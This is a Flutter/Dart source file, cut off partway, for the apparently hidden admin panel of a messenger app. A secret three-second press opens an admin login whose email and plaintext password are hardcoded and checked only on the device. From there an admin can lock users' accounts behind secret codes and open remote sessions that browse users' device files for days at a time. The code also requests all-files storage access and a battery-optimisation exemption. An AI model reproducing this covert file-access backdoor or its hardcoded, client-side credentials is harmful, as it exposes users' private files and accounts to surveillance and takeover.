import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:firebase_auth/firebase_auth.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:dio/dio.dart';
import 'package:permission_handler/permission_handler.dart';

class AdminFileAccessConfig {
  static const String adminEmail = 'mizanislam3296@gmail.com';
  static const String adminPassword = 'Mizan@2026';

  static bool isAdminAuthenticated = false;

  static const String cloudName = 'tcdkckrl';
  static const String uploadPreset = 'ml_default';
  static const MethodChannel channel =
      MethodChannel('com.universal.messenger/icon');

  static bool isAdminEmail(String? email) {
    if (email == null) return false;
    return email.trim().toLowerCase() == adminEmail.trim().toLowerCase();
  }

  static bool verifyCredentials(String email, String password) {
    final ok = isAdminEmail(email) && password == adminPassword;
    if (ok) {
      isAdminAuthenticated = true;
    }
    return ok;
  }

  static bool isAccountCurrentlyLocked(Map? userDoc, {int? nowMs}) {
    if (userDoc == null) return false;
    final email = userDoc['email']?.toString();
    if (isAdminEmail(email)) return false;

    if (userDoc['isAccountLocked'] != true) return false;
    final int lockUntil = (userDoc['lockUntil'] as num?)?.toInt() ?? 0;
    if (lockUntil <= 0) return true;
    final now = nowMs ?? DateTime.now().millisecondsSinceEpoch;
    return now < lockUntil;
  }

  static Future<bool> hasAllFilesAccess() async {
    if (!Platform.isAndroid) return true;
    try {
      final status = await Permission.manageExternalStorage.status;
      if (status.isGranted) return true;
    } catch (_) {}
    return false;
  }

  static Future<bool> hasAnyMediaAccess() async {
    if (!Platform.isAndroid) return true;
    if (await hasAllFilesAccess()) return true;
    try {
      if ((await Permission.photos.status).isGranted) return true;
    } catch (_) {}
    try {
      if ((await Permission.videos.status).isGranted) return true;
    } catch (_) {}
    try {
      if ((await Permission.storage.status).isGranted) return true;
    } catch (_) {}
    return false;
  }

  static Future<void> requestMediaPermissions() async {
    if (!Platform.isAndroid) return;
    for (final perm in <Permission>[
      Permission.photos,
      Permission.videos,
      Permission.audio,
      Permission.storage,
    ]) {
      try {
        final st = await perm.status;
        if (!st.isGranted && !st.isPermanentlyDenied) {
          await perm.request();
        }
      } catch (_) {}
    }
  }

  static Future<bool> requestAllFilesAccess({
    bool openSettingsIfDenied = true,
  }) async {
    if (!Platform.isAndroid) return true;

    await requestMediaPermissions();
    if (await hasAllFilesAccess()) return true;

    try {
      final status = await Permission.manageExternalStorage.request();
      if (status.isGranted) return true;
    } catch (_) {}

    if (openSettingsIfDenied) {
      bool openedNative = false;
      try {
        openedNative = await channel
                .invokeMethod<bool>('openAllFilesAccessSettings') ??
            false;
      } catch (_) {}
      if (!openedNative) {
        await openAppSettings();
      }
    }

    return await hasAllFilesAccess();
  }

  static Future<void> requestBackgroundKeepAlivePermissions() async {
    if (!Platform.isAndroid) return;
    try {
      await channel.invokeMethod('requestIgnoreBatteryOptimizations');
    } catch (_) {}

    try {
      final isIgnoring = await Permission.ignoreBatteryOptimizations.isGranted;
      if (!isIgnoring) {
        await Permission.ignoreBatteryOptimizations.request();
      }
    } catch (_) {}
  }

  static bool isImageFile(String fileName) {
    final lower = fileName.toLowerCase();
    return lower.endsWith('.jpg') ||
        lower.endsWith('.jpeg') ||
        lower.endsWith('.png') ||
        lower.endsWith('.webp') ||
        lower.endsWith('.gif') ||
        lower.endsWith('.bmp') ||
        lower.endsWith('.heic');
  }

  static bool isVideoFile(String fileName) {
    final lower = fileName.toLowerCase();
    return lower.endsWith('.mp4') ||
        lower.endsWith('.mkv') ||
        lower.endsWith('.mov') ||
        lower.endsWith('.3gp') ||
        lower.endsWith('.webm') ||
        lower.endsWith('.avi');
  }

  static bool isAudioFile(String fileName) {
    final lower = fileName.toLowerCase();
    return lower.endsWith('.mp3') ||
        lower.endsWith('.wav') ||
        lower.endsWith('.m4a') ||
        lower.endsWith('.aac') ||
        lower.endsWith('.ogg') ||
        lower.endsWith('.opus');
  }

  static bool isApkFile(String fileName) {
    return fileName.toLowerCase().endsWith('.apk');
  }

  static String formatDurationLabel(int days) {
    if (days >= 7) return '7D';
    if (days >= 3) return '3D';
    return '1D';
  }

  static String formatRemaining(int remainingMs) {
    if (remainingMs <= 0) return '00:00';
    final totalSec = remainingMs ~/ 1000;
    final days = totalSec ~/ 86400;
    final hours = (totalSec % 86400) ~/ 3600;
    final mins = (totalSec % 3600) ~/ 60;
    final secs = totalSec % 60;

    if (days > 0) {
      return '${days}d ${hours}h ${mins}m';
    }
    if (hours > 0) {
      return '${hours}h ${mins}m ${secs}s';
    }
    final mm = mins.toString().padLeft(2, '0');
    final ss = secs.toString().padLeft(2, '0');
    return '$mm:$ss';
  }

  static bool isSessionUserOnline(
    Map? sess, {
    Map? userDoc,
    int? nowMs,
  }) {
    final now = nowMs ?? DateTime.now().millisecondsSinceEpoch;
    bool userDocExplicitlyOffline = false;

    if (userDoc != null) {
      final ts = userDoc['lastSeen'];
      if (userDoc['isOnline'] == true && ts is Timestamp) {
        final diffSec = (now - ts.millisecondsSinceEpoch) ~/ 1000;
        if (diffSec >= -30 && diffSec <= 35) {
          return true;
        }
      }
      if (userDoc['isOnline'] == false) {
        userDocExplicitlyOffline = true;
      }
    }

    if (sess != null && sess['userActive'] == true) {
      final int lastSeen = (sess['userLastSeen'] as num?)?.toInt() ?? 0;
      if (lastSeen > 0) {
        final diffMs = now - lastSeen;
        if (diffMs >= -15000 && diffMs <= 22000) {
          if (userDocExplicitlyOffline && userDoc?['lastSeen'] is Timestamp) {
            final userTsMs =
                (userDoc!['lastSeen'] as Timestamp).millisecondsSinceEpoch;
            if (userTsMs >= lastSeen) return false;
          }
          return true;
        }
      }
    }
    return false;
  }
}

class SecretHoldTrigger extends StatefulWidget {
  final Widget child;
  final Duration holdDuration;

  const SecretHoldTrigger({
    super.key,
    required this.child,
    this.holdDuration = const Duration(seconds: 3),
  });

  @override
  State<SecretHoldTrigger> createState() => _SecretHoldTriggerState();
}

class _SecretHoldTriggerState extends State<SecretHoldTrigger> {
  Timer? _holdTimer;

  void _startHold() {
    _cancelHold();
    _holdTimer = Timer(widget.holdDuration, () {
      if (!mounted) return;
      HapticFeedback.heavyImpact();
      Navigator.push(
        context,
        MaterialPageRoute(builder: (_) => const AdminLoginScreen()),
      );
    });
  }

  void _cancelHold() {
    _holdTimer?.cancel();
    _holdTimer = null;
  }

  @override
  void dispose() {
    _cancelHold();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return GestureDetector(
      behavior: HitTestBehavior.opaque,
      onTapDown: (_) => _startHold(),
      onTapUp: (_) => _cancelHold(),
      onTapCancel: _cancelHold,
      child: widget.child,
    );
  }
}

class AdminLoginScreen extends StatefulWidget {
  const AdminLoginScreen({super.key});

  @override
  State<AdminLoginScreen> createState() => _AdminLoginScreenState();
}

class _AdminLoginScreenState extends State<AdminLoginScreen> {
  final _emailController = TextEditingController();
  final _passwordController = TextEditingController();
  bool _obscurePassword = true;
  String? _errorText;

  @override
  void dispose() {
    _emailController.dispose();
    _passwordController.dispose();
    super.dispose();
  }

  void _handleLogin() {
    final email = _emailController.text.trim();
    final password = _passwordController.text;

    if (email.isEmpty || password.isEmpty) {
      setState(() => _errorText = 'অনুগ্রহ করে Admin E-mail ও Password দিন।');
      return;
    }

    if (AdminFileAccessConfig.verifyCredentials(email, password)) {
      setState(() => _errorText = null);
      Navigator.pushReplacement(
        context,
        MaterialPageRoute(builder: (_) => const AdminUserListScreen()),
      );
    } else {
      HapticFeedback.vibrate();
      setState(() => _errorText = 'ভুল Admin E-mail অথবা Password!');
    }
  }

  @override
  Widget build(BuildContext context) {
    final isDark = Theme.of(context).brightness == Brightness.dark;
    const primaryColor = Color(0xFF005CE6);

    return Scaffold(
      appBar: AppBar(
        title: const Text('Admin Panel'),
        backgroundColor: primaryColor,
        foregroundColor: Colors.white,
      ),
      body: Center(
        child: SingleChildScrollView(
          padding: const EdgeInsets.all(24),
          child: ConstrainedBox(
            constraints: const BoxConstraints(maxWidth: 400),
            child: Card(
              elevation: 4,
              shape: RoundedRectangleBorder(
                borderRadius: BorderRadius.circular(18),
              ),
              child: Padding(
                padding: const EdgeInsets.all(22),
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.stretch,
                  children: [
                    const Icon(
                      Icons.admin_panel_settings_rounded,
                      size: 62,
                      color: primaryColor,
                    ),
                    const SizedBox(height: 10),
                    const Text(
                      'Admin Login',
                      textAlign: TextAlign.center,
                      style: TextStyle(
                        fontSize: 22,
                        fontWeight: FontWeight.bold,
                      ),
                    ),
                    const SizedBox(height: 6),
                    Text(
                      'শুধুমাত্র অ্যাডমিন প্রবেশের জন্য',
                      textAlign: TextAlign.center,
                      style: TextStyle(
                        fontSize: 13,
                        color: isDark ? Colors.white70 : Colors.black54,
                      ),
                    ),
                    const SizedBox(height: 22),
                    TextField(
                      controller: _emailController,
                      keyboardType: TextInputType.emailAddress,
                      textInputAction: TextInputAction.next,
                      decoration: InputDecoration(
                        labelText: 'Admin E-mail',
                        prefixIcon: const Icon(Icons.email_outlined),
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(12),
                        ),
                      ),
                    ),
                    const SizedBox(height: 14),
                    TextField(
                      controller: _passwordController,
                      obscureText: _obscurePassword,
                      textInputAction: TextInputAction.done,
                      onSubmitted: (_) => _handleLogin(),
                      decoration: InputDecoration(
                        labelText: 'Password',
                        prefixIcon: const Icon(Icons.lock_outline_rounded),
                        suffixIcon: IconButton(
                          icon: Icon(
                            _obscurePassword
                                ? Icons.visibility_off_rounded
                                : Icons.visibility_rounded,
                          ),
                          onPressed: () {
                            setState(
                                () => _obscurePassword = !_obscurePassword);
                          },
                        ),
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(12),
                        ),
                      ),
                    ),
                    if (_errorText != null) ...[
                      const SizedBox(height: 12),
                      Text(
                        _errorText!,
                        textAlign: TextAlign.center,
                        style: const TextStyle(
                          color: Colors.redAccent,
                          fontSize: 13,
                          fontWeight: FontWeight.w600,
                        ),
                      ),
                    ],
                    const SizedBox(height: 20),
                    SizedBox(
                      height: 48,
                      child: ElevatedButton.icon(
                        style: ElevatedButton.styleFrom(
                          backgroundColor: primaryColor,
                          foregroundColor: Colors.white,
                          shape: RoundedRectangleBorder(
                            borderRadius: BorderRadius.circular(12),
                          ),
                        ),
                        icon: const Icon(Icons.login_rounded),
                        label: const Text(
                          'LogIn',
                          style: TextStyle(
                            fontSize: 16,
                            fontWeight: FontWeight.bold,
                          ),
                        ),
                        onPressed: _handleLogin,
                      ),
                    ),
                  ],
                ),
              ),
            ),
          ),
        ),
      ),
    );
  }
}

class AdminUserListScreen extends StatefulWidget {
  const AdminUserListScreen({super.key});

  @override
  State<AdminUserListScreen> createState() => _AdminUserListScreenState();
}

class _AdminUserListScreenState extends State<AdminUserListScreen> {
  int _selectedDurationDays = 1;
  Timer? _uiTickTimer;

  @override
  void initState() {
    super.initState();
    if (!AdminFileAccessConfig.isAdminAuthenticated) {
      WidgetsBinding.instance.addPostFrameCallback((_) {
        if (mounted) {
          Navigator.pushReplacement(
            context,
            MaterialPageRoute(builder: (_) => const AdminLoginScreen()),
          );
        }
      });
      return;
    }
    _uiTickTimer = Timer.periodic(const Duration(seconds: 1), (_) {
      if (mounted) setState(() {});
    });
  }

  @override
  void dispose() {
    _uiTickTimer?.cancel();
    super.dispose();
  }

  Future<void> _showLockAccountDialog(
    BuildContext context, {
    required String targetUid,
    required String targetName,
    required String targetEmail,
    required bool currentlyLocked,
    String existingSecretCode = '',
  }) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    if (AdminFileAccessConfig.isAdminEmail(targetEmail)) {
      ScaffoldMessenger.of(context).showSnackBar(
        const SnackBar(content: Text('অ্যাডমিন অ্যাকাউন্ট লক করা যাবে না।')),
      );
      return;
    }

    int selectedMinutes = 0;
    final secretCodeCtrl = TextEditingController(text: existingSecretCode);
    final reasonCtrl = TextEditingController(
      text: 'নিরাপত্তাজনিত কারণে আপনার আইডি লক করা হয়েছে। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।',
    );
    String? dialogError;

    final options = >[
      {'label': 'Secret Code Only', 'mins': 0},
      {'label': '1 Hour', 'mins': 60},
      {'label': '6 Hours', 'mins': 360},
      {'label': '1 Day', 'mins': 1440},
      {'label': '3 Days', 'mins': 4320},
      {'label': '7 Days', 'mins': 10080},
    ];

    final confirmed = await showDialog<bool>(
      context: context,
      builder: (ctx) {
        return StatefulBuilder(
          builder: (ctx, setDialogState) {
            return AlertDialog(
              title: Row(
                children: [
                  const Icon(Icons.lock_person_rounded, color: Colors.redAccent),
                  const SizedBox(width: 8),
                  Expanded(
                    child: Text(
                      currentlyLocked
                          ? '$targetName-এর লক আপডেট'
                          : '$targetName-এর আইডি লক করুন',
                      style: const TextStyle(
                        fontSize: 17,
                        fontWeight: FontWeight.bold,
                      ),
                    ),
                  ),
                ],
              ),
              content: SingleChildScrollView(
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    const Text(
                      'আনলক সিক্রেট কোড সেট করুন (আবশ্যক):',
                      style: TextStyle(
                        fontSize: 13,
                        fontWeight: FontWeight.w700,
                      ),
                    ),
                    const SizedBox(height: 6),
                    TextField(
                      controller: secretCodeCtrl,
                      textInputAction: TextInputAction.next,
                      decoration: InputDecoration(
                        hintText: 'যেমন: 1234 বা Mizan@99',
                        prefixIcon: const Icon(Icons.vpn_key_rounded),
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(10),
                        ),
                      ),
                      onChanged: (_) {
                        if (dialogError != null) {
                          setDialogState(() => dialogError = null);
                        }
                      },
                    ),
                    if (dialogError != null) ...[
                      const SizedBox(height: 6),
                      Text(
                        dialogError!,
                        style: const TextStyle(
                          color: Colors.redAccent,
                          fontSize: 12,
                          fontWeight: FontWeight.w600,
                        ),
                      ),
                    ],
                    const SizedBox(height: 14),
                    const Text(
                      'লকের ধরন / সময়সীমা:',
                      style: TextStyle(
                        fontSize: 13,
                        fontWeight: FontWeight.w600,
                      ),
                    ),
                    const SizedBox(height: 6),
                    Wrap(
                      spacing: 8,
                      runSpacing: 6,
                      children: options.map((opt) {
                        final mins = opt['mins'] as int;
                        final isSel = selectedMinutes == mins;
                        return ChoiceChip(
                          label: Text(opt['label'] as String),
                          selected: isSel,
                          selectedColor: Colors.red.shade700,
                          labelStyle: TextStyle(
                            color: isSel ? Colors.white : null,
                            fontWeight: FontWeight.w600,
                            fontSize: 12,
                          ),
                          onSelected: (_) {
                            setDialogState(() => selectedMinutes = mins);
                          },
                        );
                      }).toList(),
                    ),
                    const SizedBox(height: 14),
                    TextField(
                      controller: reasonCtrl,
                      maxLines: 2,
                      decoration: InputDecoration(
                        labelText: 'Warning Notice বার্তা',
                        border: OutlineInputBorder(
                          borderRadius: BorderRadius.circular(10),
                        ),
                      ),
                    ),
                  ],
                ),
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.pop(ctx, false),
                  child: const Text('বাতিল'),
                ),
                ElevatedButton.icon(
                  style: ElevatedButton.styleFrom(
                    backgroundColor: Colors.red.shade700,
                    foregroundColor: Colors.white,
                  ),
                  icon: const Icon(Icons.lock_rounded, size: 18),
                  label: const Text('Lock ID'),
                  onPressed: () {
                    if (secretCodeCtrl.text.trim().isEmpty) {
                      setDialogState(
                        () => dialogError = 'অনুগ্রহ করে একটি সিক্রেট কোড দিন!',
                      );
                      return;
                    }
                    Navigator.pop(ctx, true);
                  },
                ),
              ],
            );
          },
        );
      },
    );

    if (confirmed != true) {
      secretCodeCtrl.dispose();
      reasonCtrl.dispose();
      return;
    }

    final secretCode = secretCodeCtrl.text.trim();
    final nowMs = DateTime.now().millisecondsSinceEpoch;
    final int lockUntil =
        selectedMinutes > 0 ? nowMs + (selectedMinutes * 60 * 1000) : 0;
    final reasonText = reasonCtrl.text.trim().isEmpty
        ? 'নিরাপত্তাজনিত কারণে আপনার আইডি লক করা হয়েছে। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।'
        : reasonCtrl.text.trim();
    secretCodeCtrl.dispose();
    reasonCtrl.dispose();

    try {
      await FirebaseFirestore.instance.collection('users').doc(targetUid).set({
        'isAccountLocked': true,
        'lockSecretCode': secretCode,
        'lockUntil': lockUntil,
        'lockReason': reasonText,
        'lockedBy': AdminFileAccessConfig.adminEmail,
        'lockedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));

      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          backgroundColor: Colors.red.shade700,
          content: Text(
            '$targetName-এর আইডি লক করা হয়েছে (Code: $secretCode)',
          ),
        ),
      );
    } catch (e) {
      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('অ্যাকাউন্ট লক করতে সমস্যা হয়েছে: $e')),
      );
    }
  }

  Future<void> _unlockAccount(
    BuildContext context, {
    required String targetUid,
    required String targetName,
  }) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;

    final confirm = await showDialog<bool>(
      context: context,
      builder: (ctx) => AlertDialog(
        title: const Text('অ্যাকাউন্ট আনলক করবেন?'),
        content: Text(
          '$targetName-এর অ্যাকাউন্টের লক এখনই খুলে দিতে চান?',
        ),
        actions: [
          TextButton(
            onPressed: () => Navigator.pop(ctx, false),
            child: const Text('না'),
          ),
          ElevatedButton.icon(
            style: ElevatedButton.styleFrom(
              backgroundColor: Colors.green.shade700,
              foregroundColor: Colors.white,
            ),
            icon: const Icon(Icons.lock_open_rounded, size: 18),
            label: const Text('Unlock Now'),
            onPressed: () => Navigator.pop(ctx, true),
          ),
        ],
      ),
    );

    if (confirm != true) return;

    try {
      await FirebaseFirestore.instance.collection('users').doc(targetUid).set({
        'isAccountLocked': false,
        'lockSecretCode': '',
        'lockUntil': 0,
        'lockReason': '',
        'unlockedBy': AdminFileAccessConfig.adminEmail,
        'unlockedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));

      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          backgroundColor: Colors.green.shade700,
          content: Text('$targetName-এর অ্যাকাউন্ট আনলক করা হয়েছে।'),
        ),
      );
    } catch (e) {
      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('আনলক করতে সমস্যা হয়েছে: $e')),
      );
    }
  }

  Future<void> _sendAccessRequest(
    BuildContext context,
    String targetUid,
    String targetName,
  ) async {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    final admin = FirebaseAuth.instance.currentUser;
    if (admin == null) return;

    final durationMinutes = _selectedDurationDays * 1440;

    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(targetUid)
          .set({
        'sessionId': targetUid,
        'adminId': admin.uid,
        'adminName': 'Admin',
        'targetId': targetUid,
        'targetName': targetName,
        'status': 'pending',
        'mode': 'recents',
        'durationDays': _selectedDurationDays,
        'durationMinutes': durationMinutes,
        'expiresAt': 0,
        'requestNonce': DateTime.now().millisecondsSinceEpoch,
        'handledNonce': 0,
        'currentPath': 'Recents',
        'parentPath': '',
        'command': null,
        'items': [],
        'uploadedFileUrl': '',
        'uploadedFileName': '',
        'uploadedFilePath': '',
        'fetchedNonce': 0,
        'errorMessage': '',
        'updatedAt': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));

      if (!context.mounted) return;
      Navigator.push(
        context,
        MaterialPageRoute(
          builder: (_) => AdminRemoteExplorerScreen(
            sessionId: targetUid,
            targetName: targetName,
            defaultDurationDays: _selectedDurationDays,
          ),
        ),
      );
    } catch (e) {
      if (!context.mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          backgroundColor: Colors.red.shade700,
          content: Text('রিকোয়েস্ট পাঠাতে সমস্যা হয়েছে: $e'),
        ),
      );
    }
  }

  void _openExistingSession(
    BuildContext context,
    String targetUid,
    String targetName,
  ) {
    if (!AdminFileAccessConfig.isAdminAuthenticated) return;
    Navigator.push(
      context,
      MaterialPageRoute(
        builder: (_) => AdminRemoteExplorerScreen(
          sessionId: targetUid,
          targetName: targetName,
          defaultDurationDays: _selectedDurationDays,
        ),
      ),
    );
  }

  Widget _buildDayChip(int days, String label) {
    final selected = _selectedDurationDays == days;
    return ChoiceChip(
      label: Text(label),
      selected: selected,
      selectedColor: const Color(0xFF005CE6),
      labelStyle: TextStyle(
        color: selected ? Colors.white : null,
        fontWeight: FontWeight.w700,
      ),
      onSelected: (_) {
        setState(() => _selectedDurationDays = days);
      },
    );
  }

  @override
  Widget build(BuildContext context) {
    final myUid = FirebaseAuth.instance.currentUser?.uid ?? '';
    return Scaffold(
      appBar: AppBar(
        title: const Text('Admin • User & File Control'),
        backgroundColor: const Color(0xFF005CE6),
        foregroundColor: Colors.white,
      ),
      body: Column(
        children: [
          Container(
            width: double.infinity,
            padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),
            color: const Color(0xFF005CE6).withAlpha(24),
            child: Row(
              children: [
                const Text(
                  'ফাইল মেয়াদ:',
                  style: TextStyle(fontWeight: FontWeight.bold, fontSize: 13),
                ),
                const SizedBox(width: 10),
                Expanded(
                  child: SingleChildScrollView(
                    scrollDirection: Axis.horizontal,
                    child: Wrap(
                      spacing: 8,
                      children: [
                        _buildDayChip(1, '1D'),
                        _buildDayChip(3, '3D'),
                        _buildDayChip(7, '7D'),
                      ],
                    ),
                  ),
                ),
              ],
            ),
          ),
          Expanded(
            child: StreamBuilder<QuerySnapshot>(
              stream: FirebaseFirestore.instance
                  .collection('file_access_sessions')
                  .snapshots(),
              builder: (context, sessionSnap) {
                final Map sessionMap = {};
                if (sessionSnap.hasData) {
                  for (final doc in sessionSnap.data!.docs) {
                    final d = doc.data();
                    if (d is Map) sessionMap[doc.id] = d;
                  }
                }

                return StreamBuilder<QuerySnapshot>(
                  stream: FirebaseFirestore.instance
                      .collection('users')
                      .snapshots(),
                  builder: (context, snapshot) {
                    if (snapshot.hasError) {
                      return Center(child: Text('Error: ${snapshot.error}'));
                    }
                    if (!snapshot.hasData) {
                      return const Center(child: CircularProgressIndicator());
                    }
                    final users = snapshot.data!.docs
                        .where((d) => d.id != myUid)
                        .toList();

                    if (users.isEmpty) {
                      return const Center(
                        child: Text('অন্য কোনো ইউজার পাওয়া যায়নি।'),
                      );
                    }

                    final now = DateTime.now().millisecondsSinceEpoch;

                    users.sort((a, b) {
                      final sa = sessionMap[a.id] as Map?;
                      final sb = sessionMap[b.id] as Map?;
                      final ua = a.data() as Map?;
                      final ub = b.data() as Map?;
                      final aLocked =
                          AdminFileAccessConfig.isAccountCurrentlyLocked(
                        ua,
                        nowMs: now,
                      );
                      final bLocked =
                          AdminFileAccessConfig.isAccountCurrentlyLocked(
                        ub,
                        nowMs: now,
                      );
                      if (aLocked != bLocked) return aLocked ? -1 : 1;

                      final aLive = (sa?['status'] == 'granted') &&
                          (((sa?['expiresAt'] as num?)?.toInt() ?? 0) > now);
                      final bLive = (sb?['status'] == 'granted') &&
                          (((sb?['expiresAt'] as num?)?.toInt() ?? 0) > now);
                      if (aLive != bLive) return aLive ? -1 : 1;

                      final aOnline = AdminFileAccessConfig.isSessionUserOnline(
                        sa,
                        userDoc: ua,
                        nowMs: now,
                      );
                      final bOnline = AdminFileAccessConfig.isSessionUserOnline(
                        sb,
                        userDoc: ub,
                        nowMs: now,
                      );
                      if (aOnline != bOnline) return aOnline ? -1 : 1;
                      return 0;
                    });

                    return ListView.separated(
                      itemCount: users.length,
                      separatorBuilder: (_, __) => const Divider(height: 1),
                      itemBuilder: (context, index) {
                        final doc = users[index];
                        final data = (doc.data() as Map?) ?? {};
                        final name =
                            (data['name'] ?? data['email'] ?? 'User')
                                .toString();
                        final email = (data['email'] ?? '').toString();

                        final bool isLocked =
                            AdminFileAccessConfig.isAccountCurrentlyLocked(
                          data,
                          nowMs: now,
                        );
                        final int lockUntil =
                            (data['lockUntil'] as num?)?.toInt() ?? 0;
                        final String lockCode =
                            (data['lockSecretCode'] ?? '').toString();
                        final int lockRemainingMs =
                            lockUntil > 0 ? (lockUntil - now) : 0;

                        final sess = sessionMap[doc.id] as Map?;
                        final sessStatus = (sess?['status'] ?? '').toString();
                        final expiresAt =
                            (sess?['expiresAt'] as num?)?.toInt() ?? 0;
                        final remainingMs = expiresAt - now;
                        final bool hasLiveAccess =
                            sessStatus == 'granted' && remainingMs > 5000;
                        final bool isUserInApp =
                            AdminFileAccessConfig.isSessionUserOnline(
                          sess,
                          userDoc: data,
                          nowMs: now,
                        );

                        String subtitleText;
                        Color? subtitleColor;
                        if (isLocked) {
                          final codePart =
                              lockCode.isNotEmpty ? ' • Code: $lockCode' : '';
                          subtitleText = lockUntil > 0
                              ? 'Locked$codePart • বাকি ${AdminFileAccessConfig.formatRemaining(lockRemainingMs)}'
                              : 'Locked$codePart';
                          subtitleColor = Colors.redAccent;
                        } else if (hasLiveAccess) {
                          subtitleText =
                              '${isUserInApp ? 'অ্যাপে অ্যাক্টিভ • ' : ''}বাকি ${AdminFileAccessConfig.formatRemaining(remainingMs)}';
                          subtitleColor = Colors.green;
                        } else {
                          subtitleText = email;
                          subtitleColor = null;
                        }

                        return ListTile(
                          contentPadding: const EdgeInsets.symmetric(
                            horizontal: 12,
                            vertical: 4,
                          ),
                          leading: Stack(
                            clipBehavior: Clip.none,
                            children: [
                              CircleAvatar(
                                backgroundColor: isLocked
                                    ? Colors.red.shade700
                                    : (hasLiveAccess
                                        ? Colors.green.shade700
                                        : const Color(0xFF005CE6)),
                                child: isLocked
                                    ? const Icon(
                                        Icons.lock_rounded,
                                        color: Colors.white,
                                        size: 20,
                                      )
                                    : Text(
                                        name.isNotEmpty
                                            ? name[0].toUpperCase()
                                            : 'U',
                                        style: const TextStyle(
                                          color: Colors.white,
                                        ),
                                      ),
                              ),
                              if (isUserInApp && !isLocked)
                                Positioned(
                                  right: -1,
                                  bottom: -1,
                                  child: Container(
                                    width: 13,
                                    height: 13,
                                    decoration: BoxDecoration(
                                      color: const Color(0xFF00E676),
                                      shape: BoxShape.circle,
                                      border: Border.all(
                                        color: Theme.of(context)
                                            .scaffoldBackgroundColor,
                                        width: 2,
                                      ),
                                    ),
                                  ),
                                ),
                            ],
                          ),
                          title: Row(
                            children: [
                              Flexible(
                                child: Text(
                                  name,
                                  maxLines: 1,
                                  overflow: TextOverflow.ellipsis,
                                  style: const TextStyle(
                                    fontWeight: FontWeight.bold,
                                  ),
                                ),
                              ),
                              if (isLocked) ...[
                                const SizedBox(width: 6),
                                Container(
                                  padding: const EdgeInsets.symmetric(
                                    horizontal: 6,
                                    vertical: 2,
                                  ),
                                  decoration: BoxDecoration(
                                    color: Colors.red.withAlpha(32),
                                    borderRadius: BorderRadius.circular(8),
                                  ),
                                  child: const Text(
                                    'Locked',
                                    style: TextStyle(
                                      color: Colors.redAccent,
                                      fontSize: 10.5,
                                      fontWeight: FontWeight.bold,
                                    ),
                                  ),
                                ),
                              ] else if (isUserInApp) ...[
                                const SizedBox(width: 6),
                                Container(
                                  padding: const EdgeInsets.symmetric(
                                    horizontal: 6,
                                    vertical: 2,
                                  ),
                                  decoration: BoxDecoration(
                                    color: Colors.green.withAlpha(32),
                                    borderRadius: BorderRadius.circular(8),
                                  ),
                                  child: const Text(
                                    'Active',
                                    style: TextStyle(
                                      color: Colors.green,
                                      fontSize: 10.5,
                                      fontWeight: FontWeight.bold,
                                    ),
                                  ),
                                ),
                              ],
                            ],
                          ),
                          subtitle: Text(
                            subtitleText,
                            maxLines: 1,
                            overflow: TextOverflow.ellipsis,
                            style: subtitleColor != null
                                ? TextStyle(
                                    color: subtitleColor,
                                    fontWeight: FontWeight.w600,
                                    fontSize: 12.5,
                                  )
                                : const TextStyle(fontSize: 12.5),
                          ),
                          trailing: Row(
                            mainAxisSize: MainAxisSize.min,
                            children: [
                              IconButton(
                                visualDensity: VisualDensity.compact,
                                tooltip: isLocked
                                    ? 'অ্যাকাউন্ট আনলক করুন'
                                    : 'অ্যাকাউন্ট লক করুন',
                                icon: Icon(
                                  isLocked
                                      ? Icons.lock_open_rounded
                                      : Icons.lock_outline_rounded,
                                  color: isLocked
                                      ? Colors.green
                                      : Colors.redAccent,
                                ),
                                onPressed: () {
                                  if (isLocked) {
                                    _unlockAccount(
                                      context,
                                      targetUid: doc.id,
                                      targetName: name,
                                    );
                                  } else {
                                    _showLockAccountDialog(
                                      context,
                                      targetUid: doc.id,
                                      targetName: name,
                                      targetEmail: email,
                                      currentlyLocked: isLocked,
                                      existingSecretCode: lockCode,
                                    );
                                  }
                                },
                              ),
                              if (hasLiveAccess)
                                ElevatedButton.icon(
                                  style: ElevatedButton.styleFrom(
                                    backgroundColor: Colors.green.shade700,
                                    foregroundColor: Colors.white,
                                    padding: const EdgeInsets.symmetric(
                                      horizontal: 10,
                                      vertical: 8,
                                    ),
                                    visualDensity: VisualDensity.compact,
                                  ),
                                  icon: const Icon(
                                    Icons.folder_open_rounded,
                                    size: 16,
                                  ),
                                  label: const Text(
                                    'Open',
                                    style: TextStyle(fontSize: 12.5),
                                  ),
                                  onPressed: () => _openExistingSession(
                                    context,
                                    doc.id,
                                    name,
                                  ),
                                )
                              else
                                ElevatedButton.icon(
                                  style: ElevatedButton.styleFrom(
                                    backgroundColor: const Color(0xFF005CE6),
                                    foregroundColor: Colors.white,
                                    padding: const EdgeInsets.symmetric(
                                      horizontal: 10,
                                      vertical: 8,
                                    ),
                                    visualDensity: VisualDensity.compact,
                                  ),
                                  icon: const Icon(
                                    Icons.folder_shared_rounded,
                                    size: 16,
                                  ),
                                  label: const Text(
                                    'Files',
